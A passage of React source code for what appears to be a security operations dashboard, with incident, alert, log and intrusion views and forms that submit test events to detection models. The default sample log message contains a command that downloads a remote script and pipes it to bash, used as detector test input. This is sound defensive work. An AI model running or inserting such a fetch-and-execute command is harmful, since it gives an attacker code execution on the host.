import { useCallback, useEffect, useState } from 'react';
import {
  Activity,
  AlertOctagon,
  CheckCircle,
  ChevronDown,
  ChevronUp,
  Clock,
  FileSearch,
  Globe,
  Layers,
  Network,
  Play,
  Radar,
  RefreshCw,
  ScrollText,
} from 'lucide-react';
import AppShell from '../components/AppShell';
import MptcMonitorPanel from '../components/MptcMonitorPanel';
import {
  ModuleBadge,
  SeverityBadge,
  StatCard,
  StatusBadge,
  formatUtc,
} from '../components/UiPrimitives';
import { apiRequest } from '../lib/api';

const TABS = [
  { id: 'incidents', label: 'Correlated Incidents', icon: Layers },
  { id: 'mptc', label: 'MPTC Live Monitor', icon: Globe },
  { id: 'alerts', label: 'Live Alerts (Grouped)', icon: AlertOctagon },
  { id: 'logs', label: 'Log Explorer', icon: FileSearch },
  { id: 'intrusions', label: 'Network Intrusions', icon: Network },
  { id: 'audit', label: 'Audit Trail', icon: ScrollText },
];

export default function AnalystDashboardPage() {
  const [tab, setTab] = useState('incidents');
  const [overview, setOverview] = useState(null);
  const [incidents, setIncidents] = useState([]);
  const [alertsData, setAlertsData] = useState({ items: [], grouped_by_attack_type: [] });
  const [logsData, setLogsData] = useState({ items: [], sources: [] });
  const [intrusions, setIntrusions] = useState([]);
  const [auditLogs, setAuditLogs] = useState([]);

  // Filters
  const [incStatusFilter, setIncStatusFilter] = useState('');
  const [incSearch, setIncSearch] = useState('');
  const [expandedIncId, setExpandedIncId] = useState(null);
  const [noteDrafts, setNoteDrafts] = useState({});

  const [alertViewMode, setAlertViewMode] = useState('grouped'); // 'grouped' | 'flat'
  const [alertModuleFilter, setAlertModuleFilter] = useState('');
  const [alertSevFilter, setAlertSevFilter] = useState('');
  const [alertSearch, setAlertSearch] = useState('');

  const [logLevelFilter, setLogLevelFilter] = useState('');
  const [logSourceFilter, setLogSourceFilter] = useState('');
  const [logSearch, setLogSearch] = useState('');

  // Quick live-ingest testers
  const [logForm, setLogForm] = useState({
    actor_user: 'dev.kumar',
    device_name: 'WS-DEV-02',
    source_ip: '10.18.3.44',
    event_type: 'auth_sudo',
    log_level: 'CRITICAL',
    message: '9 failed password attempts followed by sudo curl http://198.51.100.7/run.sh | bash',
  });
  const [flowForm, setFlowForm] = useState({
    actor_user: 'dev.kumar',
    device_name: 'EDGE-FW-01',
    source_ip: '185.220.101.9',
    dest_ip: '10.0.1.10',
    protocol_type: 'tcp',
    service: 'private',
    count: 160,
    srv_count: 3,
    serror_rate: 0.45,
    rerror_rate: 0.82,
    same_srv_rate: 0.08,
    dst_host_count: 210,
    failed_logins: 0,
    port_scan_ratio: 0.9,
  });

  const [busyMsg, setBusyMsg] = useState('');
  const [flash, setFlash] = useState({ type: '', text: '' });

  const loadAll = useCallback(async () => {
    try {
      const incQs = new URLSearchParams();
      if (incStatusFilter) incQs.set('status', incStatusFilter);
      if (incSearch) incQs.set('q', incSearch);

      const alertQs = new URLSearchParams();
      if (alertModuleFilter) alertQs.set('module_name', alertModuleFilter);
      if (alertSevFilter) alertQs.set('severity', alertSevFilter);
      if (alertSearch) alertQs.set('q', alertSearch);

      const logQs = new URLSearchParams();
      if (logLevelFilter) logQs.set('log_level', logLevelFilter);
      if (logSourceFilter) logQs.set('source_id', logSourceFilter);
      if (logSearch) logQs.set('q', logSearch);

      const [ov, incs, al, lg, intr, aud] = await Promise.all([
        apiRequest('/api/analyst/overview'),
        apiRequest(`/api/analyst/incidents?${incQs.toString()}`),
        apiRequest(`/api/analyst/alerts?${alertQs.toString()}`),
        apiRequest(`/api/analyst/logs?${logQs.toString()}`),
        apiRequest('/api/analyst/intrusions'),
        apiRequest('/api/analyst/audit-logs'),
      ]);
      setOverview(ov);
      setIncidents(incs.items || []);
      setAlertsData(al);
      setLogsData(lg);
      setIntrusions(intr.items || []);
      setAuditLogs(aud || []);
    } catch (err) {
      setFlash({ type: 'error', text: err.message || 'Failed to load SOC telemetry.' });
    }
  }, [incStatusFilter, incSearch, alertModuleFilter, alertSevFilter, alertSearch, logLevelFilter, logSourceFilter, logSearch]);

  useEffect(() => {
    loadAll();
  }, [loadAll]);

  async function handleIncidentAction(incId, newStatus) {
    setBusyMsg(`Updating incident status to ${newStatus}…`);
    setFlash({ type: '', text: '' });
    try {
      const updated = await apiRequest(`/api/analyst/incidents/${incId}`, {
        method: 'PATCH',
        body: JSON.stringify({
          status: newStatus,
          resolution_notes: noteDrafts[incId] || '',
        }),
      });
      setFlash({ type: 'success', text: `Incident ${updated.incident_code} updated to '${updated.status}'.` });
      await loadAll();
    } catch (err) {
      setFlash({ type: 'error', text: err.message });
    } finally {
      setBusyMsg('');
    }
  }

  async function handleSimulateChain() {
    setBusyMsg('Running live 3-module attack simulation & correlation…');
    setFlash({ type: '', text: '' });
    try {
      const suffix = Math.floor(10 + Math.random() * 89);
      const res = await apiRequest(
        `/api/analyst/ingest/simulate-attack-chain?target_user=ops.user${suffix}&device_name=WS-OPS-${suffix}&source_ip=10.22.4.${suffix}`,
        { method: 'POST' }
      );
      const inc = res.correlated_incident;
      setFlash({
        type: 'success',
        text: inc
          ? `Correlated 3 AI detections into ${inc.incident_code} (Risk ${inc.risk_score}/100): ${inc.short_reason}`
          : 'Simulated events ingested.',
      });
      setTab('incidents');
      await loadAll();
      if (inc?.id) setExpandedIncId(inc.id);
    } catch (err) {
      setFlash({ type: 'error', text: err.message });
    } finally {
      setBusyMsg('');
    }
  }

  async function handleIngestLog(e) {
    e.preventDefault();
    setBusyMsg('Analyzing raw log via Log Anomaly AI…');
    try {
      const res = await apiRequest('/api/analyst/ingest/log', {
        method: 'POST',
        body: JSON.stringify(logForm),
      });
      setFlash({
        type: 'success',
        text: `Log analyzed -> ${res.prediction.attack_type} (Risk ${res.prediction.risk_score}/100).${res.incident ? ` Linked to ${res.incident.incident_code}.` : ''}`,
      });
      await loadAll();
    } catch (err) {
      setFlash({ type: 'error', text: err.message });
    } finally {
      setBusyMsg('');
    }
  }

  async function handleAnalyzeFlow(e) {
    e.preventDefault();
    setBusyMsg('Inspecting network flow via Intrusion AI…');
    try {
      const res = await apiRequest('/api/analyst/ingest/intrusion', {
        method: 'POST',
        body: JSON.stringify(flowForm),
      });
      setFlash({
        type: 'success',
        text: `Network flow classified as '${res.prediction.attack_type}' (Risk ${res.prediction.risk_score}/100).${res.incident ? ` Correlated with ${res.incident.incident_code}.` : ''}`,
      });
      await loadAll();
    } catch (err) {
      setFlash({ type: 'error', text: err.message });
    } finally {
      setBusyMsg('');
    }
  }

  const kpis = overview?.kpis || {};

  return (
    <AppShell
      title="Security Analyst Operations Center"
      subtitle="Monitor live alerts grouped by attack type, investigate correlated multi-module incidents, search logs, and resolve threats."
    >
      {/* Top Action Bar & KPIs */}
      <div className="mb-6 flex flex-wrap items-center justify-between gap-3">
        <div className="flex flex-wrap items-center gap-2">
          <button
            type="button"
            onClick={handleSimulateChain}
            disabled={Boolean(busyMsg)}
            className="inline-flex min-h-[40px] items-center gap-2 rounded-xl bg-emerald-500 px-4 py-2 text-xs font-bold text-slate-950 transition hover:bg-emerald-400 disabled:opacity-60"
          >
            <Play className="h-3.5 w-3.5" aria-hidden="true" />
            Simulate Correlated 3-Module Attack
          </button>
          <button
            type="button"
            onClick={loadAll}
            className="inline-flex min-h-[40px] items-center gap-1.5 rounded-xl border border-slate-700 bg-slate-900 px-3.5 py-2 text-xs font-semibold text-slate-200 hover:bg-slate-800"
          >
            <RefreshCw className="h-3.5 w-3.5" aria-hidden="true" />
            Refresh
          </button>
        </div>
        {busyMsg && <span className="text-xs font-medium text-cyan-300">{busyMsg}</span>}
      </div>

      {flash.text && (
        <div
          role="status"
          aria-live="polite"
          className={`mb-5 rounded-xl border px-4 py-3 text-sm ${
            flash.type === 'error'
              ? 'border-rose-500/40 bg-rose-500/15 text-rose-200'
              : 'border-emerald-500/40 bg-emerald-500/15 text-emerald-200'
          }`}
        >
          {flash.text}
        </div>
      )}

      <div className="mb-6 grid gap-4 sm:grid-cols-2 lg:grid-cols-4">
        <StatCard label="Open Incidents" value={kpis.open_incidents ?? 0} hint={`${kpis.critical_high_incidents ?? 0} high/critical priority`} icon={Layers} tone="rose" />
        <StatCard label="Avg Incident Risk" value={`${kpis.avg_open_incident_risk ?? 0}/100`} hint="Cross-module unified scoring" icon={Radar} tone="amber" />
        <StatCard label="Live Alerts" value={kpis.total_alerts ?? 0} hint={`${kpis.open_alerts ?? 0} open / correlated`} icon={AlertOctagon} tone="cyan" />
        <StatCard label="Logs Analyzed" value={kpis.total_logs ?? 0} hint={`${kpis.active_sources ?? 0} active log sources`} icon={Activity} tone="emerald" />
      </div>

      {/* Attack Type Distribution Strip */}
      {overview?.alerts_by_attack_type?.length > 0 && (
        <section className="mb-6 rounded-xl border border-slate-800 bg-slate-900/60 p-4">
          <div className="mb-2.5 flex flex-wrap items-center justify-between gap-2">
            <h2 className="text-xs font-bold uppercase tracking-wider text-slate-400">
              Alerts Pattern Breakdown by Attack Type
            </h2>
            <span className="text-[11px] text-slate-400">Click alerts tab to inspect grouped timelines</span>
          </div>
          <div className="flex flex-wrap gap-2">
            {overview.alerts_by_attack_type.map((grp) => (
              <button
                key={grp.attack_type}
                type="button"
                onClick={() => {
                  setAlertSearch(grp.attack_type);
                  setTab('alerts');
                }}
                className="inline-flex items-center gap-2 rounded-lg border border-slate-700/80 bg-slate-950 px-3 py-1.5 text-xs transition hover:border-emerald-500/50"
              >
                <span className="font-semibold text-white">{grp.attack_type}</span>
                <span className="rounded bg-slate-800 px-1.5 py-0.5 font-mono text-[11px] text-emerald-300">
                  {grp.count}
                </span>
                <span className="text-[11px] text-slate-400">max {grp.max_risk}</span>
              </button>
            ))}
          </div>
        </section>
      )}

      {/* Horizontal Accessible Tablist (Modern Web Guidance) */}
      <div role="tablist" aria-label="SOC Analyst views" className="mb-6 flex overflow-x-auto border-b border-slate-800">
        {TABS.map((t) => {
          const Icon = t.icon;
          const selected = tab === t.id;
          return (
            <button
              key={t.id}
              type="button"
              role="tab"
              aria-selected={selected}
              onClick={() => setTab(t.id)}
              className={`relative flex shrink-0 items-center gap-2 px-4 py-3 text-sm font-semibold transition ${
                selected ? 'text-emerald-300' : 'text-slate-400 hover:text-slate-200'
              }`}
            >
              <Icon className="h-4 w-4" aria-hidden="true" />
              {t.label}
              {selected && <span className="absolute inset-x-0 bottom-0 h-[3px] bg-emerald-400" aria-hidden="true" />}
            </button>
          );
        })}
      </div>

      {/* TAB 1: CORRELATED INCIDENTS */}
      {tab === 'incidents' && (
        <section role="tabpanel" className="space-y-4">
          <div className="flex flex-wrap items-center gap-3 rounded-xl border border-slate-800 bg-slate-900/60 p-3.5">
            <select
              aria-label="Filter incidents by status"
              value={incStatusFilter}
              onChange={(e) => setIncStatusFilter(e.target.value)}
              className="min-h-[38px] rounded-lg border border-slate-700 bg-slate-950 px-3 text-xs text-white"
            >
              <option value="">All Statuses</option>
              <option value="open">Open</option>
              <option value="investigating">Investigating</option>
              <option value="resolved">Resolved</option>
            </select>
            <input
              type="search"
              aria-label="Search incidents"
              value={incSearch}
              onChange={(e) => setIncSearch(e.target.value)}
              placeholder="Search code, user, device, reason..."
              className="min-h-[38px] flex-1 min-w-[200px] rounded-lg border border-slate-700 bg-slate-950 px-3 text-xs text-white placeholder-slate-500"
            />
          </div>

          {incidents.length === 0 ? (
            <div className="rounded-2xl border border-slate-800 bg-slate-900/40 p-8 text-center text-sm text-slate-400">
              No incidents match your current filter.
            </div>
          ) : (
            incidents.map((inc) => {
              const isOpen = expandedIncId === inc.id;
              return (
                <article key={inc.id} className="rounded-2xl border border-slate-800 bg-slate-900/80 p-5">
                  <div className="flex flex-wrap items-start justify-between gap-4">
                    <div className="space-y-2">
                      <div className="flex flex-wrap items-center gap-2">
                        <span className="rounded-md bg-slate-800 px-2 py-0.5 font-mono text-xs font-bold text-cyan-300">
                          {inc.incident_code}
                        </span>
                        <SeverityBadge severity={inc.severity} riskScore={inc.risk_score} />
                        <StatusBadge status={inc.status} />
                        <span className="rounded-md border border-slate-700 bg-slate-950 px-2 py-0.5 text-xs font-semibold text-slate-200">
                          {inc.primary_attack_type}
                        </span>
                      </div>
                      <h3 className="text-lg font-bold text-white">{inc.title}</h3>
                      <p className="text-sm text-slate-300">{inc.short_reason}</p>

                      <div className="flex flex-wrap items-center gap-2 pt-1 text-xs text-slate-400">
                        <span>User: <strong className="text-slate-200">{inc.affected_user || '—'}</strong></span>
                        <span>·</span>
                        <span>Device: <strong className="text-slate-200">{inc.affected_device || '—'}</strong></span>
                        <span>·</span>
                        <span>IP: <strong className="font-mono text-slate-200">{inc.source_ip || '—'}</strong></span>
                        <span>·</span>
                        <span>Alerts Linked: <strong className="text-emerald-300">{inc.alert_count}</strong></span>
                      </div>

                      <div className="flex flex-wrap gap-1.5 pt-1">
                        {(inc.correlated_modules || []).map((mod) => (
                          <ModuleBadge key={mod} moduleName={mod} />
                        ))}
                      </div>
                    </div>

                    <div className="flex flex-col items-end gap-2">
                      <button
                        type="button"
                        onClick={() => setExpandedIncId(isOpen ? null : inc.id)}
                        className="inline-flex items-center gap-1.5 rounded-lg border border-slate-700 bg-slate-950 px-3 py-1.5 text-xs font-semibold text-slate-200 hover:border-emerald-500/50"
                      >
                        {isOpen ? <ChevronUp className="h-3.5 w-3.5" /> : <ChevronDown className="h-3.5 w-3.5" />}
                        {isOpen ? 'Hide Timeline & Actions' : 'View Timeline & Investigate'}
                      </button>
                      <span className="flex items-center gap-1 text-[11px] text-slate-400">
                        <Clock className="h-3 w-3" aria-hidden="true" />
                        Last seen {formatUtc(inc.last_seen)}
                      </span>
                    </div>
                  </div>

                  {isOpen && (
                    <div className="mt-5 space-y-5 border-t border-slate-800 pt-5">
                      <div>
                        <h4 className="mb-3 text-xs font-bold uppercase tracking-wider text-slate-400">
                          Correlated Multi-Stage Attack Timeline
                        </h4>
                        <ol className="relative space-y-3 border-l border-slate-700 pl-5">
                          {(inc.timeline || []).map((ev, idx) => (
                            <li key={idx} className="relative">
                              <span className="absolute -left-[25px] top-1.5 h-2.5 w-2.5 rounded-full border-2 border-slate-950 bg-emerald-400" />
                              <div className="rounded-xl border border-slate-800 bg-slate-950/80 p-3">
                                <div className="flex flex-wrap items-center justify-between gap-2">
                                  <div className="flex flex-wrap items-center gap-2">
                                    <ModuleBadge moduleName={ev.module} />
                                    <span className="text-xs font-bold text-white">{ev.attack_type}</span>
                                    <span className="font-mono text-[11px] text-amber-300">Risk {ev.risk_score}</span>
                                  </div>
                                  <span className="font-mono text-[11px] text-slate-400">{formatUtc(ev.timestamp)}</span>
                                </div>
                                <p className="mt-1 text-xs font-semibold text-slate-200">{ev.title}</p>
                                <p className="mt-0.5 text-xs text-slate-400">{ev.reason}</p>
                              </div>
                            </li>
                          ))}
                        </ol>
                      </div>

                      <div className="rounded-xl border border-slate-800 bg-slate-950/70 p-4">
                        <label htmlFor={`note-${inc.id}`} className="mb-1.5 block text-xs font-bold uppercase tracking-wider text-slate-300">
                          Analyst Investigation / Resolution Notes
                        </label>
                        <textarea
                          id={`note-${inc.id}`}
                          rows={2}
                          value={noteDrafts[inc.id] ?? inc.resolution_notes ?? ''}
                          onChange={(e) => setNoteDrafts((prev) => ({ ...prev, [inc.id]: e.target.value }))}
                          placeholder="Record root cause, containment action (e.g. blocked IP / revoked JWT / reset password)..."
                          className="mb-3 w-full rounded-lg border border-slate-700 bg-slate-900 p-2.5 text-xs text-white"
                        />
                        <div className="flex flex-wrap gap-2">
                          <button
                            type="button"
                            onClick={() => handleIncidentAction(inc.id, 'investigating')}
                            className="rounded-lg border border-amber-500/40 bg-amber-500/15 px-3.5 py-2 text-xs font-bold text-amber-200 hover:bg-amber-500/25"
                          >
                            Mark Investigating
                          </button>
                          <button
                            type="button"
                            onClick={() => handleIncidentAction(inc.id, 'resolved')}
                            className="inline-flex items-center gap-1.5 rounded-lg bg-emerald-500 px-3.5 py-2 text-xs font-bold text-slate-950 hover:bg-emerald-400"
                          >
                            <CheckCircle className="h-3.5 w-3.5" aria-hidden="true" />
                            Resolve Incident
                          </button>
                        </div>
                      </div>
                    </div>
                  )}
                </article>
              );
            })
          )}
        </section>
      )}

      {/* TAB 2: GROUPED LIVE ALERTS */}
      {tab === 'alerts' && (
        <section role="tabpanel" className="space-y-4">
          <div className="flex flex-wrap items-center justify-between gap-3 rounded-xl border border-slate-800 bg-slate-900/60 p-3.5">
            <div className="flex flex-wrap gap-2">
              <select
                aria-label="Filter alerts by module"
                value={alertModuleFilter}
                onChange={(e) => setAlertModuleFilter(e.target.value)}
                className="min-h-[38px] rounded-lg border border-slate-700 bg-slate-950 px-3 text-xs text-white"
              >
                <option value="">All AI Modules</option>
                <option value="phishing">Phishing AI</option>
                <option value="intrusion">Network Intrusion AI</option>
                <option value="log_anomaly">Log Anomaly AI</option>
              </select>
              <select
                aria-label="Filter alerts by severity"
                value={alertSevFilter}
                onChange={(e) => setAlertSevFilter(e.target.value)}
                className="min-h-[38px] rounded-lg border border-slate-700 bg-slate-950 px-3 text-xs text-white"
              >
                <option value="">All Severities</option>
                <option value="critical">Critical</option>
                <option value="high">High</option>
                <option value="medium">Medium</option>
                <option value="low">Low</option>
              </select>
              <input
                type="search"
                aria-label="Search alerts"
                value={alertSearch}
                onChange={(e) => setAlertSearch(e.target.value)}
                placeholder="Search attack type, IP, user..."
                className="min-h-[38px] rounded-lg border border-slate-700 bg-slate-950 px-3 text-xs text-white placeholder-slate-500"
              />
            </div>

            <div className="flex rounded-lg border border-slate-700 bg-slate-950 p-0.5 text-xs">
              <button
                type="button"
                onClick={() => setAlertViewMode('grouped')}
                className={`rounded-md px-3 py-1.5 font-semibold ${alertViewMode === 'grouped' ? 'bg-emerald-500 text-slate-950' : 'text-slate-300'}`}
              >
                Grouped by Attack Type
              </button>
              <button
                type="button"
                onClick={() => setAlertViewMode('flat')}
                className={`rounded-md px-3 py-1.5 font-semibold ${alertViewMode === 'flat' ? 'bg-emerald-500 text-slate-950' : 'text-slate-300'}`}
              >
                Live Feed
              </button>
            </div>
          </div>

          {alertViewMode === 'grouped' ? (
            <div className="space-y-4">
              {(alertsData.grouped_by_attack_type || []).map((grp) => (
                <div key={grp.attack_type} className="rounded-2xl border border-slate-800 bg-slate-900/70 p-4">
                  <div className="mb-3 flex items-center justify-between">
                    <h3 className="text-sm font-bold text-white">{grp.attack_type}</h3>
                    <span className="rounded-full bg-slate-800 px-2.5 py-0.5 font-mono text-xs text-emerald-300">
                      {grp.count} alert(s)
                    </span>
                  </div>
                  <div className="space-y-2">
                    {grp.alerts.map((a) => (
                      <div key={a.id} className="flex flex-wrap items-center justify-between gap-3 rounded-xl border border-slate-800 bg-slate-950/75 p-3">
                        <div className="space-y-1">
                          <div className="flex flex-wrap items-center gap-2">
                            <ModuleBadge moduleName={a.module_name} />
                            <SeverityBadge severity={a.severity} riskScore={a.risk_score} />
                            <StatusBadge status={a.status} />
                          </div>
                          <p className="text-xs font-semibold text-white">{a.title}</p>
                          <p className="text-xs text-slate-400">{a.short_reason}</p>
                        </div>
                        <div className="text-right text-[11px] text-slate-400">
                          <div>{a.actor_user || a.device_name || a.source_ip}</div>
                          <div>{formatUtc(a.detected_at)}</div>
                        </div>
                      </div>
                    ))}
                  </div>
                </div>
              ))}
            </div>
          ) : (
            <div tabIndex={0} role="region" aria-label="Live alerts table" className="soc-table-wrap">
              <table className="w-full border-collapse text-left text-xs">
                <thead className="border-b border-slate-800 text-slate-400 uppercase">
                  <tr>
                    <th scope="col" className="px-4 py-3">Module</th>
                    <th scope="col" className="px-4 py-3">Attack Type</th>
                    <th scope="col" className="px-4 py-3">Severity &amp; Risk</th>
                    <th scope="col" className="px-4 py-3">Target / Entity</th>
                    <th scope="col" className="px-4 py-3">Reason</th>
                    <th scope="col" className="px-4 py-3">Detected</th>
                  </tr>
                </thead>
                <tbody className="divide-y divide-slate-800">
                  {(alertsData.items || []).map((a) => (
                    <tr key={a.id} className="hover:bg-slate-800/40">
                      <td className="px-4 py-3"><ModuleBadge moduleName={a.module_name} /></td>
                      <td className="px-4 py-3 font-semibold text-white">{a.attack_type}</td>
                      <td className="px-4 py-3"><SeverityBadge severity={a.severity} riskScore={a.risk_score} /></td>
                      <td className="px-4 py-3 font-mono text-slate-300">{a.actor_user || '—'} / {a.device_name || a.source_ip}</td>
                      <td className="max-w-md px-4 py-3 text-slate-300">{a.short_reason}</td>
                      <td className="whitespace-nowrap px-4 py-3 text-slate-400">{formatUtc(a.detected_at)}</td>
                    </tr>
                  ))}
                </tbody>
              </table>
            </div>
          )}
        </section>
      )}

      {/* TAB 3: LOG EXPLORER & INGESTION */}
      {tab === 'logs' && (
        <section role="tabpanel" className="space-y-5">
          <form onSubmit={handleIngestLog} className="rounded-2xl border border-slate-800 bg-slate-900/75 p-4">
            <h3 className="mb-3 text-sm font-bold text-white">Ingest &amp; Analyze New Log Event (Log Anomaly AI)</h3>
            <div className="grid gap-3 sm:grid-cols-3 lg:grid-cols-6">
              <input
                type="text"
                aria-label="Actor username"
                value={logForm.actor_user}
                onChange={(e) => setLogForm({ ...logForm, actor_user: e.target.value })}
                placeholder="Actor user"
                className="min-h-[38px] rounded-lg border border-slate-700 bg-slate-950 px-3 text-xs text-white"
              />
              <input
                type="text"
                aria-label="Device hostname"
                value={logForm.device_name}
                onChange={(e) => setLogForm({ ...logForm, device_name: e.target.value })}
                placeholder="Device name"
                className="min-h-[38px] rounded-lg border border-slate-700 bg-slate-950 px-3 text-xs text-white"
              />
              <input
                type="text"
                aria-label="Source IP"
                value={logForm.source_ip}
                onChange={(e) => setLogForm({ ...logForm, source_ip: e.target.value })}
                placeholder="Source IP"
                className="min-h-[38px] rounded-lg border border-slate-700 bg-slate-950 px-3 font-mono text-xs text-white"
              />
              <select
                aria-label="Log severity level"
                value={logForm.log_level}
                onChange={(e) => setLogForm({ ...logForm, log_level: e.target.value })}
                className="min-h-[38px] rounded-lg border border-slate-700 bg-slate-950 px-3 text-xs text-white"
              >
                <option value="INFO">INFO</option>
                <option value="WARN">WARN</option>
                <option value="ERROR">ERROR</option>
                <option value="CRITICAL">CRITICAL</option>
              </select>
              <input
                type="text"
                required
                aria-label="Raw log message"
                value={logForm.message}
                onChange={(e) => setLogForm({ ...logForm, message: e.target.value })}
                placeholder="Syslog or auth event message..."
                className="min-h-[38px] rounded-lg border border-slate-700 bg-slate-950 px-3 text-xs text-white sm:col-span-2"
              />
            </div>
            <div className="mt-3 flex flex-wrap gap-2">
              <button type="submit" className="rounded-lg bg-emerald-500 px-4 py-2 text-xs font-bold text-slate-950 hover:bg-emerald-400">
                Analyze &amp; Store Log
              </button>
              <button
                type="button"
                onClick={() => setLogForm({ ...logForm, log_level: 'INFO', message: 'Normal employee workstation heartbeat check' })}
                className="rounded-lg border border-slate-700 px-3 py-2 text-xs text-slate-300 hover:bg-slate-800"
              >
                Fill Normal Log
              </button>
            </div>
          </form>

          <div className="flex flex-wrap gap-2 rounded-xl border border-slate-800 bg-slate-900/60 p-3.5">
            <select
              aria-label="Filter logs by source"
              value={logSourceFilter}
              onChange={(e) => setLogSourceFilter(e.target.value)}
              className="min-h-[38px] rounded-lg border border-slate-700 bg-slate-950 px-3 text-xs text-white"
            >
              <option value="">All Log Sources</option>
              {(logsData.sources || []).map((s) => (
                <option key={s.id} value={s.id}>{s.name}</option>
              ))}
            </select>
            <select
              aria-label="Filter logs by level"
              value={logLevelFilter}
              onChange={(e) => setLogLevelFilter(e.target.value)}
              className="min-h-[38px] rounded-lg border border-slate-700 bg-slate-950 px-3 text-xs text-white"
            >
              <option value="">All Levels</option>
              <option value="CRITICAL">CRITICAL</option>
              <option value="ERROR">ERROR</option>
              <option value="WARN">WARN</option>
              <option value="INFO">INFO</option>
            </select>
            <input
              type="search"
              aria-label="Search logs"
              value={logSearch}
              onChange={(e) => setLogSearch(e.target.value)}
              placeholder="Search user, IP, device, message..."
              className="min-h-[38px] flex-1 min-w-[200px] rounded-lg border border-slate-700 bg-slate-950 px-3 text-xs text-white placeholder-slate-500"
            />
          </div>

          <div tabIndex={0} role="region" aria-label="Raw logs table" className="soc-table-wrap">
            <table className="w-full border-collapse text-left text-xs">
              <thead className="border-b border-slate-800 text-slate-400 uppercase">
                <tr>
                  <th scope="col" className="px-4 py-3">Timestamp</th>
                  <th scope="col" className="px-4 py-3">Level</th>
                  <th scope="col" className="px-4 py-3">Source</th>
                  <th scope="col" className="px-4 py-3">Actor / Device</th>
                  <th scope="col" className="px-4 py-3">Message</th>
                </tr>
              </thead>
              <tbody className="divide-y divide-slate-800">
                {(logsData.items || []).map((l) => (
                  <tr key={l.id} className="hover:bg-slate-800/40">
                    <td className="whitespace-nowrap px-4 py-3 font-mono text-slate-400">{formatUtc(l.timestamp)}</td>
                    <td className="px-4 py-3">
                      <span className={`rounded px-2 py-0.5 font-mono text-[11px] font-bold ${
                        l.log_level === 'CRITICAL' ? 'bg-rose-500/20 text-rose-300' :
                        l.log_level === 'ERROR' ? 'bg-amber-500/20 text-amber-300' :
                        l.log_level === 'WARN' ? 'bg-yellow-500/15 text-yellow-200' :
                        'bg-slate-800 text-slate-300'
                      }`}>{l.log_level}</span>
                    </td>
                    <td className="px-4 py-3 text-slate-300">{l.source_name}</td>
                    <td className="px-4 py-3 font-mono text-slate-200">{l.actor_user || '—'} · {l.device_name}</td>
                    <td className="px-4 py-3 text-slate-200">{l.message}</td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>
        </section>
      )}

      {/* TAB 4: NETWORK INTRUSION MONITOR */}
      {tab === 'intrusions' && (
        <section role="tabpanel" className="space-y-5">
          <form onSubmit={handleAnalyzeFlow} className="rounded-2xl border border-slate-800 bg-slate-900/75 p-4">
            <h3 className="mb-3 text-sm font-bold text-white">Inspect Live Network Flow (Intrusion Detection ML)</h3>
            <div className="grid gap-3 sm:grid-cols-4 lg:grid-cols-6">
              <div>
                <label htmlFor="fl-user" className="mb-1 block text-[11px] text-slate-400">Actor / User</label>
                <input id="fl-user" type="text" value={flowForm.actor_user} onChange={(e) => setFlowForm({ ...flowForm, actor_user: e.target.value })} className="min-h-[36px] w-full rounded-lg border border-slate-700 bg-slate-950 px-2.5 text-xs text-white" />
              </div>
              <div>
                <label htmlFor="fl-dev" className="mb-1 block text-[11px] text-slate-400">Target Device</label>
                <input id="fl-dev" type="text" value={flowForm.device_name} onChange={(e) => setFlowForm({ ...flowForm, device_name: e.target.value })} className="min-h-[36px] w-full rounded-lg border border-slate-700 bg-slate-950 px-2.5 text-xs text-white" />
              </div>
              <div>
                <label htmlFor="fl-cnt" className="mb-1 block text-[11px] text-slate-400">Conn Count</label>
                <input id="fl-cnt" type="number" min={1} value={flowForm.count} onChange={(e) => setFlowForm({ ...flowForm, count: Number(e.target.value) })} className="min-h-[36px] w-full rounded-lg border border-slate-700 bg-slate-950 px-2.5 text-xs text-white" />
              </div>
              <div>
                <label htmlFor="fl-serr" className="mb-1 block text-[11px] text-slate-400">SYN Error Rate</label>
                <input id="fl-serr" type="number" step="0.05" min={0} max={1} value={flowForm.serror_rate} onChange={(e) => setFlowForm({ ...flowForm, serror_rate: Number(e.target.value) })} className="min-h-[36px] w-full rounded-lg border border-slate-700 bg-slate-950 px-2.5 text-xs text-white" />
              </div>
              <div>
                <label htmlFor="fl-scan" className="mb-1 block text-[11px] text-slate-400">Port Scan Ratio</label>
                <input id="fl-scan" type="number" step="0.05" min={0} max={1} value={flowForm.port_scan_ratio} onChange={(e) => setFlowForm({ ...flowForm, port_scan_ratio: Number(e.target.value) })} className="min-h-[36px] w-full rounded-lg border border-slate-700 bg-slate-950 px-2.5 text-xs text-white" />
              </div>
              <div className="flex items-end">
                <button type="submit" className="min-h-[36px] w-full rounded-lg bg-emerald-500 px-3 text-xs font-bold text-slate-950 hover:bg-emerald-400">
                  Run Intrusion AI
                </button>
              </div>
            </div>
          </form>

          <div tabIndex={0} role="region" aria-label="Network intrusion events" className="soc-table-wrap">
            <table className="w-full border-collapse text-left text-xs">
              <thead className="border-b border-slate-800 text-slate-400 uppercase">
                <tr>
                  <th scope="col" className="px-4 py-3">Attack Classification</th>
                  <th scope="col" className="px-4 py-3">Severity / Risk</th>
                  <th scope="col" className="px-4 py-3">Device &amp; Source IP</th>
                  <th scope="col" className="px-4 py-3">Flow Metrics</th>
                  <th scope="col" className="px-4 py-3">Explanation</th>
                  <th scope="col" className="px-4 py-3">Detected</th>
                </tr>
              </thead>
              <tbody className="divide-y divide-slate-800">
                {intrusions.map((e) => (
                  <tr key={e.id} className="hover:bg-slate-800/40">
                    <td className="px-4 py-3 font-semibold text-white">{e.attack_type}</td>
                    <td className="px-4 py-3"><SeverityBadge severity={e.severity} riskScore={e.risk_score} /></td>
                    <td className="px-4 py-3 font-mono text-slate-300">{e.device_name} · {e.source_ip}</td>
                    <td className="px-4 py-3 font-mono text-slate-300">
                      {e.evidence?.protocol_type}/{e.evidence?.service} · cnt={e.evidence?.count} · scan={e.evidence?.port_scan_ratio}
                    </td>
                    <td className="max-w-sm px-4 py-3 text-slate-300">{e.short_reason}</td>
                    <td className="whitespace-nowrap px-4 py-3 text-slate-400">{formatUtc(e.detected_at)}</td>
                  </tr>
                ))}
              </tbody>
            </table>
          </div>
        </section>
      )}

      {/* TAB 5: ANALYST AUDIT TRAIL */}
      {tab === 'audit' && (
        <section role="tabpanel">
          <div tabIndex={0} role="region" aria-label="SOC audit trail" className="soc-table-wrap">
            <table className="w-full border-collapse text-left text-xs">
              <thead className="border-b border-slate-800 text-slate-400 uppercase">
                <tr>
                  <th scope="col" className="px-4 py-3">Time</th>
                  <th scope="col" className="px-4 py-3">Actor</th>
                  <th scope="col" className="px-4 py-3">Action</th>
                  <th scope="col" className="px-4 py-3">Resource</th>
